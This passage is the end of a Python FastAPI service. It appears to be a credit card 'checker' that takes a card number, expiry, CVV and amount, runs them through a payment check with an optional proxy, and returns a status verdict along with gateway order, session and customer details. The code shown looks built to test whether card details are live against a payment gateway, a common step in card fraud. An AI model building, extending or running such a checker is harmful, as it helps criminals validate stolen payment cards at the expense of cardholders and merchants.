    try:
        amount_f = float(amount)
    except (ValueError, TypeError):
        amount_f = 0.0

    if mode not in ("integratedGroup", "page"):
        raise HTTPException(status_code=400, detail="mode must be integratedGroup or page")

    try:
        result = await run_check(card_num, mm, yy, cvv, amount_f, mode,
                                  proxy=proxy or None)
    except Exception as e:
        raise HTTPException(status_code=500, detail=f"check error: {str(e)[:200]}")

    return JSONResponse(content={
        "Response": " ".join(str(result.get("message", "")).split()),
        "amount": f"{amount_f:.2f}",
        "time": round(float(result.get("elapsed", 0.0)), 2),
        "status": result.get("verdict", "ERROR"),
        "session_id": result.get("session_id"),
        "order_id": result.get("order_id"),
        "cf_payment_id": result.get("cf_payment_id"),
        "customer": result.get("customer"),
    })

if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=5000)
